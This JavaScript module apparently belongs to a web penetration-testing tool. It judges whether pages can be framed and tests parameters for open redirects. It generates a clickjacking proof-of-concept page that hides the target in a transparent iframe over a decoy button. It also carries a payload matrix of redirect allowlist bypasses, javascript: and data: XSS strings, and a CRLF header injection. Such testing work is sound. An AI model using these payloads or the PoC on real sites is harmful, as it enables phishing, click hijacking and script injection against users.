// Analysis behind the Clickjacking PoC builder and the Open-redirect tester (pure: no DOM, no
// network — the dialogs fetch, this decides).

/** [[name, value]] header pairs and the body of a response given as text (head, blank line, body). */
export function splitResponse(text) {
  const t = String(text || '').replace(/\r\n/g, '\n');
  const cut = t.indexOf('\n\n');
  const head = cut === -1 ? t : t.slice(0, cut);
  const body = cut === -1 ? '' : t.slice(cut + 2);
  const [first = '', ...lines] = head.split('\n');
  const status = +((/^HTTP\/[\d.]+\s+(\d{3})/.exec(first) || [])[1] || 0);
  const headers = lines.map((l) => { const i = l.indexOf(':'); return i > 0 ? [l.slice(0, i).trim(), l.slice(i + 1).trim()] : null; }).filter(Boolean);
  return { status, headers, body };
}
const all = (headers, name) => headers.filter(([k]) => k.toLowerCase() === name).map(([, v]) => v);

// ---------------------------------------------------------------- clickjacking

const BUSTER = /\b(?:top|window\.top|parent)\s*(?:!==?|===?)\s*(?:self|window(?:\.self)?)\b|\b(?:self|window(?:\.self)?)\s*(?:!==?|===?)\s*(?:top|window\.top|parent)\b|\btop\.location(?:\.href)?\s*=|\bwindow\.top\.location|\bparent\.frames\.length|\bwindow\.frameElement\b|\bframeElement\b/;

/** X-Frame-Options as browsers apply it (HTML standard): { state, value } */
export function parseXfo(headers) {
  const raw = all(headers, 'x-frame-options').join(',');
  const vals = [...new Set(raw.split(',').map((x) => x.trim().toLowerCase()).filter(Boolean))];
  if (!vals.length) return { state: 'none', value: '' };
  if (vals.length > 1) {
    // conflicting values that include a known one block; anything else is ignored
    return vals.some((v) => v === 'deny' || v === 'sameorigin' || v === 'allowall') ? { state: 'deny', value: raw, conflict: true } : { state: 'invalid', value: raw };
  }
  const v = vals[0];
  if (v === 'deny') return { state: 'deny', value: raw };
  if (v === 'sameorigin') return { state: 'sameorigin', value: raw };
  if (v === 'allowall') return { state: 'allow', value: raw };
  if (v.startsWith('allow-from')) return { state: 'allowfrom', value: raw };
  return { state: 'invalid', value: raw };
}

/** frame-ancestors of every enforced CSP: [{ sources: [...] }] (and report-only ones apart). */
export function parseFrameAncestors(headers) {
  const pick = (vals) => vals.flatMap((v) => v.split(',')).map((policy) => {
    const d = policy.split(';').map((x) => x.trim()).find((x) => /^frame-ancestors(\s|$)/i.test(x));
    return d ? { sources: d.split(/\s+/).slice(1).map((s) => s.toLowerCase()) } : null;
  }).filter(Boolean);
  return { enforced: pick(all(headers, 'content-security-policy')), reportOnly: pick(all(headers, 'content-security-policy-report-only')) };
}

/** Whether a frame-ancestors source list lets an attacker's https page frame it. */
function ancestorsAllowAttacker(sources) {
  if (!sources.length || sources.includes("'none'")) return { ok: false, why: "'none'" };
  const open = sources.find((s) => s === '*' || s === 'https:' || s === 'http:' || s === 'https://*' || s === 'http://*');
  if (open) return { ok: true, why: open };
  const others = sources.filter((s) => s !== "'self'");
  return { ok: false, why: sources.join(' '), hosts: others };
}

/**
 * Can a cross-site page frame this response? Returns
 *   { verdict: 'framable' | 'sandbox' | 'sameorigin' | 'blocked' | 'not-html', buster, notes: [[level, text]] }
 */
export function framingVerdict(responseText) {
  const r = splitResponse(responseText);
  const notes = [];
  const xfo = parseXfo(r.headers);
  const csp = parseFrameAncestors(r.headers);
  const ct = (all(r.headers, 'content-type')[0] || '').toLowerCase();
  const buster = BUSTER.test(r.body);
  const html = !ct || ct.includes('html');
  if (r.status >= 300 && r.status < 400) notes.push(['warn', `The page answered ${r.status} (a redirect): frame the page it leads to, usually while logged in.`]);
  if (r.status === 401 || r.status === 403) notes.push(['warn', `The page answered ${r.status}: check it with a logged-in session.`]);
  if (!html) notes.push(['info', `Content-Type ${ct || 'missing'}: clickjacking needs an interactive HTML page.`]);

  let verdict = 'framable';
  if (csp.enforced.length) {
    // every enforced policy must allow the ancestor; frame-ancestors makes browsers ignore X-Frame-Options
    const checks = csp.enforced.map((p) => ancestorsAllowAttacker(p.sources));
    const blockedBy = checks.find((c) => !c.ok);
    if (blockedBy) {
      const selfOnly = csp.enforced.every((p) => p.sources.length && p.sources.every((s) => s === "'self'"));
      verdict = selfOnly ? 'sameorigin' : 'blocked';
      notes.push(['ok', `CSP frame-ancestors ${blockedBy.why}: browsers refuse to show the page in a cross-site frame.`]);
      if (blockedBy.hosts && blockedBy.hosts.length) notes.push(['info', `Allowed to frame it: ${blockedBy.hosts.join(', ')} — an XSS or upload on one of those hosts would make it framable.`]);
    } else notes.push(['bad', `CSP frame-ancestors allows ${checks.map((c) => c.why).join(', ')}: any site can frame the page.`]);
    if (xfo.state !== 'none') notes.push(['info', `X-Frame-Options ${xfo.value} is ignored: CSP frame-ancestors takes precedence.`]);
  } else if (xfo.state === 'deny') {
    verdict = 'blocked';
    notes.push(['ok', xfo.conflict ? `X-Frame-Options has conflicting values (${xfo.value}): browsers treat that as DENY.` : 'X-Frame-Options: DENY — the page cannot be framed.']);
  } else if (xfo.state === 'sameorigin') {
    verdict = 'sameorigin';
    notes.push(['ok', 'X-Frame-Options: SAMEORIGIN — only pages of the same origin can frame it (an XSS or file upload on this origin would do).']);
  } else {
    if (xfo.state === 'allowfrom') notes.push(['bad', `X-Frame-Options ${xfo.value}: ALLOW-FROM is ignored by current browsers, so it protects nothing.`]);
    else if (xfo.state === 'invalid') notes.push(['bad', `X-Frame-Options "${xfo.value}" is not a valid value: browsers ignore it.`]);
    else if (xfo.state === 'allow') notes.push(['bad', 'X-Frame-Options: ALLOWALL — framing explicitly allowed.']);
    else notes.push(['bad', 'No X-Frame-Options and no CSP frame-ancestors: any site can frame the page.']);
  }
  if (csp.reportOnly.length && !csp.enforced.length) notes.push(['bad', 'frame-ancestors is only in Content-Security-Policy-Report-Only: reported, not enforced.']);
  if (/<meta[^>]+http-equiv\s*=\s*["']?content-security-policy[^>]+frame-ancestors/i.test(r.body)) notes.push(['info', 'frame-ancestors set in a <meta> CSP is ignored by browsers: only the header counts.']);
  if (buster) {
    if (verdict === 'framable') {
      verdict = 'sandbox';
      notes.push(['warn', 'The page has a frame-busting script: framed in a sandbox (scripts and forms allowed, top navigation not) it can no longer break out — the PoC uses one.']);
    } else notes.push(['info', 'The page also has a frame-busting script.']);
  }
  if (!html && verdict === 'framable') verdict = 'not-html';
  return { verdict, buster, xfo, csp, status: r.status, notes };
}

/**
 * Does the framed page keep the victim's session? Cookies reach a cross-site iframe only with
 * SameSite=None (Chrome treats a cookie without SameSite as Lax). flags: csrf_cookie_flags output.
 */
export function framingCookieNotes(flags) {
  const out = [];
  if (!flags || !flags.length) return out;
  const known = flags.filter((f) => f.found);
  if (!known.length) return [['info', `Session cookies ${flags.map((f) => f.name).join(', ')}: how they were set is not in History — SameSite decides whether the framed page is logged in.`]];
  const none = known.filter((f) => f.samesite === 'None');
  const lax = known.filter((f) => f.samesite !== 'None');
  if (none.length) out.push(['bad', `Cookie${none.length > 1 ? 's' : ''} ${none.map((f) => f.name).join(', ')} SameSite=None: sent into the cross-site frame — the victim is logged in inside the PoC.`]);
  if (lax.length) out.push([none.length ? 'info' : 'warn', `Cookie${lax.length > 1 ? 's' : ''} ${lax.map((f) => `${f.name} (${f.samesite || 'no SameSite = Lax'})`).join(', ')}: not sent into a cross-site frame in Chrome / Edge — ${none.length ? 'fine if the session does not need them' : 'the framed page will be logged out there (Firefox / Safari may still send them)'}.`]);
  return out;
}

/** The PoC page: the target in a transparent frame above a decoy button. */
export function clickjackHtml({ url, width = 1000, height = 700, x = 120, y = 240, decoy = 'Click me', opacity = 0.0001, sandbox = false, title = 'Clickjacking PoC' }) {
  const attr = (s) => String(s).replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const text = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const sb = sandbox ? ' sandbox="allow-forms allow-scripts allow-same-origin allow-popups allow-modals"' : '';
  return `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>${text(title)}</title>
<style>
  body { margin: 0; font: 15px system-ui, sans-serif; background: #fff; color: #111; }
  /* the target sits ON TOP and is (almost) invisible: the click meant for the decoy lands in it */
  #target { position: absolute; top: 0; left: 0; width: ${+width}px; height: ${+height}px; border: 0; opacity: ${+opacity}; z-index: 2; }
  #decoy { position: absolute; left: ${+x}px; top: ${+y}px; z-index: 1; padding: 12px 22px; background: #2563eb; color: #fff; border-radius: 8px; font-weight: 600; cursor: pointer; }
  #info { position: fixed; bottom: 8px; left: 10px; font-size: 12px; color: #666; z-index: 3; }
</style>
</head>
<body>
<div id="decoy">${text(decoy)}</div>
<iframe id="target" src="${attr(url)}"${sb}></iframe>
<div id="info">Clickjacking PoC · framed: ${text(url)}</div>
</body>
</html>
`;
}

// ---------------------------------------------------------------- open redirect

const REDIR_NAME = /^(url|uri|u|r|redirect|redirect_?ur[il]|redirecturl|redir|return|return_?to|return_?url|return_?path|returnurl|next|next_?url|continue|dest|destination|go|goto|target|to|out|view|forward|callback|callback_?url|back|back_?url|checkout_?url|login_?url|logout|logout_?url|link|location|ref|referr?er|success_?url|failure_?url|cancel_?url|error_?url|from|jump|exit|service|relay_?state|state)$/i;
const URLISH = /^(https?:|\/\/|\/|%2f|%5c|\\)/i;

/** Candidate parameters of a parsed request (csrfpoc parseRequest shape + raw text). */
export function redirectParams(text) {
  const t = String(text || '').replace(/\r\n/g, '\n');
  const cut = t.indexOf('\n\n');
  const head = cut === -1 ? t : t.slice(0, cut);
  const body = cut === -1 ? '' : t.slice(cut + 2);
  const line = head.split('\n', 1)[0];
  const lm = /^(\S+)\s+(\S+)/.exec(line) || [];
  const path = lm[2] || '/';
  const ct = ((/^content-type:\s*([^\n;]*)/im.exec(head) || [])[1] || '').toLowerCase();
  const out = [];
  const dec = (s) => { try { return decodeURIComponent(s.replace(/\+/g, ' ')); } catch { return s; } };
  const qi = path.indexOf('?');
  if (qi !== -1) for (const p of path.slice(qi + 1).split('#')[0].split('&')) { if (!p) continue; const e = p.indexOf('='); const n = dec(e === -1 ? p : p.slice(0, e)); out.push({ where: 'query', name: n, value: e === -1 ? '' : dec(p.slice(e + 1)) }); }
  if (/x-www-form-urlencoded/.test(ct)) for (const p of body.trim().split('&')) { if (!p) continue; const e = p.indexOf('='); out.push({ where: 'body', name: dec(e === -1 ? p : p.slice(0, e)), value: e === -1 ? '' : dec(p.slice(e + 1)) }); }
  if (/json/.test(ct)) {
    try {
      const o = JSON.parse(body);
      if (o && typeof o === 'object' && !Array.isArray(o)) for (const [k, v] of Object.entries(o)) if (typeof v === 'string') out.push({ where: 'json', name: k, value: v });
    } catch { /* not JSON */ }
  }
  for (const p of out) p.likely = REDIR_NAME.test(p.name) || URLISH.test(p.value);
  return out.sort((a, b) => (b.likely ? 1 : 0) - (a.likely ? 1 : 0));
}

/** The payload matrix. A = attacker host, L = the target host (for allowlist bypasses). */
export function redirectPayloads(A, L) {
  return [
    ['Absolute https', `https://${A}/`],
    ['Absolute http', `http://${A}/`],
    ['Scheme-relative //', `//${A}/`],
    ['Triple slash', `///${A}/`],
    ['Quadruple slash', `////${A}/`],
    ['Backslash /\\', `/\\${A}/`],
    ['Backslash \\/', `\\/${A}/`],
    ['Double backslash', `\\\\${A}/`],
    ['https: no slashes', `https:${A}`],
    ['https:/\\', `https:/\\${A}/`],
    ['Tab in //', `/%09/${A}/`],
    ['Encoded //', `%2F%2F${A}/`],
    ['Encoded backslash', `/%5C${A}/`],
    ['Double-encoded //', `%252F%252F${A}/`],
    ['Mixed case scheme', `HtTpS://${A}/`],
    ['Leading space', `%20https://${A}/`],
    ['Userinfo: legit@attacker', `https://${L}@${A}/`],
    ['Encoded @', `https://${L}%40${A}/`],
    ['Subdomain of attacker', `https://${L}.${A}/`],
    ['Legit host in path', `https://${A}/${L}`],
    ['Legit host in query', `https://${A}/?${L}`],
    ['Legit host in fragment', `https://${A}/#${L}`],
    ['Backslash before legit', `https://${A}\\.${L}/`],
    ['Encoded # before legit', `https://${A}%23.${L}/`],
    ['Encoded ? before legit', `https://${A}%3F.${L}/`],
    ['Null byte', `https://${A}%00.${L}/`],
    ['Path then //', `/${L}/..//${A}/`],
    ['javascript: (XSS)', 'javascript:alert(document.domain)//'],
    ['javascript: obfuscated', 'java%0d%0ascript%0d%0a:alert(document.domain)'],
    ['data: URL', 'data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+'],
    ['CRLF header injection', `%0d%0aLocation:%20https://${A}/`],
  ];
}

/** Puts a payload into a request at the chosen parameter (query / form body / JSON string). */
export function injectParam(text, param, payload) {
  const t = String(text || '').replace(/\r\n/g, '\n');
  const cut = t.indexOf('\n\n');
  let head = cut === -1 ? t : t.slice(0, cut);
  let body = cut === -1 ? '' : t.slice(cut + 2);
  // what a browser (or a link) would send: keep the payload's own %-escapes, encode what would
  // break the parameter or the request line
  const asParam = (s) => s.replace(/[ #&+"<>]|[^\x20-\x7e]/g, (c) => encodeURIComponent(c));
  const dec = (s) => { try { return decodeURIComponent(s.replace(/\+/g, ' ')); } catch { return s; } };
  const swap = (pairs) => {
    let done = false;
    const out = pairs.split('&').map((p) => {
      if (done || !p) return p;
      const e = p.indexOf('=');
      const n = e === -1 ? p : p.slice(0, e);
      if (dec(n) !== param.name) return p;
      done = true;
      return `${n}=${asParam(payload)}`;
    }).join('&');
    return done ? out : `${pairs}${pairs ? '&' : ''}${encodeURIComponent(param.name)}=${asParam(payload)}`;
  };
  if (param.where === 'query') {
    const [first, ...rest] = head.split('\n');
    const m = /^(\S+)\s+(\S+)(.*)$/.exec(first);
    if (m) {
      const qi = m[2].indexOf('?');
      const path = qi === -1 ? m[2] : m[2].slice(0, qi);
      const q = qi === -1 ? '' : m[2].slice(qi + 1);
      head = [`${m[1]} ${path}?${swap(q)}${m[3]}`, ...rest].join('\n');
    }
  } else if (param.where === 'body') {
    body = swap(body.trim());
  } else if (param.where === 'json') {
    try {
      const o = JSON.parse(body);
      o[param.name] = payload;
      body = JSON.stringify(o);
    } catch { /* leave it */ }
  }
  return cut === -1 && !body ? head : `${head}\n\n${body}`;
}

/** Where a response sends the browser: [{ how, raw }] (Location, Refresh, meta refresh, script). */
export function redirectTargets(responseText) {
  const r = splitResponse(responseText);
  const out = [];
  for (const v of all(r.headers, 'location')) out.push({ how: `${r.status || ''} Location`.trim(), raw: v });
  for (const v of all(r.headers, 'refresh')) { const m = /url\s*=\s*['"]?([^'";]+)/i.exec(v); if (m) out.push({ how: 'Refresh header', raw: m[1].trim() }); }
  const b = r.body.slice(0, 200_000);
  for (const m of b.matchAll(/<meta[^>]+http-equiv\s*=\s*["']?refresh["']?[^>]*content\s*=\s*["'][^"']*?url\s*=\s*['"]?([^"'>]+)/gi)) out.push({ how: 'meta refresh', raw: m[1].trim() });
  for (const m of b.matchAll(/(?:window\.|document\.|self\.|top\.)?location(?:\.href)?\s*=\s*["'`]([^"'`]+)["'`]|location\.(?:replace|assign)\(\s*["'`]([^"'`]+)["'`]/g)) out.push({ how: 'script redirect', raw: (m[1] || m[2]).trim() });
  return { status: r.status, headers: r.headers, targets: out };
}

const hostOf = (u) => { try { return new URL(u).hostname.toLowerCase(); } catch { return ''; } };

/** Registrable domain, near enough: example.ro, example.co.uk (a subdomain of the target is the same site). */
export function siteOf(host) {
  const l = String(host || '').toLowerCase().replace(/\.$/, '').split('.');
  if (l.length >= 3 && l[l.length - 1].length === 2 && /^(co|com|org|net|gov|ac|edu|ltd|plc|nic|sch)$/.test(l[l.length - 2])) return l.slice(-3).join('.');
  return l.slice(-2).join('.');
}

/**
 * Verdict for one probe from where it leads. hops: [{ url, status, targets }] (follow-up included).
 *   kind: redirect (lands on the attacker) | crlf | scheme (javascript:/data: target) |
 *         external (another site) | reflected (payload in the page, no redirect) | none
 */
export function redirectVerdict({ requestUrl, responseText, attacker, payload, hops = [] }) {
  const A = String(attacker).toLowerCase();
  const onAttacker = (h) => h === A || h.endsWith(`.${A}`);
  const first = redirectTargets(responseText);
  // CRLF: our own Location header made it into the response
  if (/%0d%0a/i.test(payload) && first.headers.some(([k, v]) => k.toLowerCase() === 'location' && onAttacker(hostOf(v.startsWith('//') ? `https:${v}` : v)))) {
    return { kind: 'crlf', label: 'Header injection', detail: `CRLF injected a Location header → ${A}` };
  }
  const chain = [{ url: requestUrl, status: first.status, targets: first.targets }, ...hops];
  for (let i = 0; i < chain.length; i++) {
    const step = chain[i];
    for (const t of step.targets) {
      let landed;
      try { landed = new URL(t.raw, step.url); } catch { continue; }
      const proto = landed.protocol;
      if (proto === 'javascript:' || proto === 'data:') {
        // only a script assignment runs it; browsers refuse javascript: / data: from Location and refresh
        const script = t.how === 'script redirect';
        return { kind: 'scheme', label: script ? 'Script URL executes' : `Script URL in ${t.how.replace(/^\d+ /, '')}`, detail: `${t.how}: ${t.raw.slice(0, 120)}${script ? ' — runs in the page (XSS)' : ' — browsers do not follow it, but look for other sinks of this value'}`, landing: t.raw };
      }
      const h = landed.hostname.toLowerCase();
      if (proto === 'file:' && onAttacker(h)) {
        // \\host: WHATWG browsers (Firefox) go to http(s)://host; Chromium on Windows reads a file
        // share and refuses to navigate there from a web page
        return { kind: 'redirect', label: 'Open redirect (some browsers)', detail: `${t.how}: ${t.raw} — Firefox lands on ${A}; Chrome / Edge on Windows read it as a file share and block it`, landing: `https://${h}/` };
      }
      if (onAttacker(h)) {
        const via = chain.length > 1 ? ` after ${i} redirect${i === 1 ? '' : 's'} on the site` : '';
        return { kind: 'redirect', label: 'Open redirect', detail: `${t.how} → ${landed.href}${via}`, landing: landed.href };
      }
      if (h && siteOf(h) !== siteOf(hostOf(requestUrl)) && i === chain.length - 1) {
        return { kind: 'external', label: 'Other site', detail: `${t.how} → ${landed.href} (allow-listed? check what controls it)`, landing: landed.href };
      }
    }
  }
  const body = splitResponse(responseText).body;
  const bare = payload.replace(/%([0-9a-f]{2})/gi, (m, x) => String.fromCharCode(parseInt(x, 16)));
  if (body.includes(A) || body.includes(bare)) return { kind: 'reflected', label: 'Reflected', detail: 'The payload is in the page (a link, form or script): check a DOM-based redirect' };
  const lastHop = chain[chain.length - 1];
  const stays = lastHop.targets.length ? ` (stays on the site: ${lastHop.targets[0].raw.slice(0, 80)})` : '';
  return { kind: 'none', label: 'No redirect off-site', detail: `HTTP ${first.status}${stays}` };
}

/** The next on-site hop to follow, or null (never fetches another host). */
export function nextHop(stepUrl, targets, siteHost) {
  for (const t of targets) {
    try {
      const u = new URL(t.raw, stepUrl);
      if ((u.protocol === 'http:' || u.protocol === 'https:') && u.hostname.toLowerCase() === siteHost.toLowerCase()) return u.href;
      return null;
    } catch { /* try the next */ }
  }
  return null;
}

export const REDIRECT_RANK = { redirect: 6, crlf: 6, scheme: 5, external: 3, reflected: 2, none: 0, error: 0 };
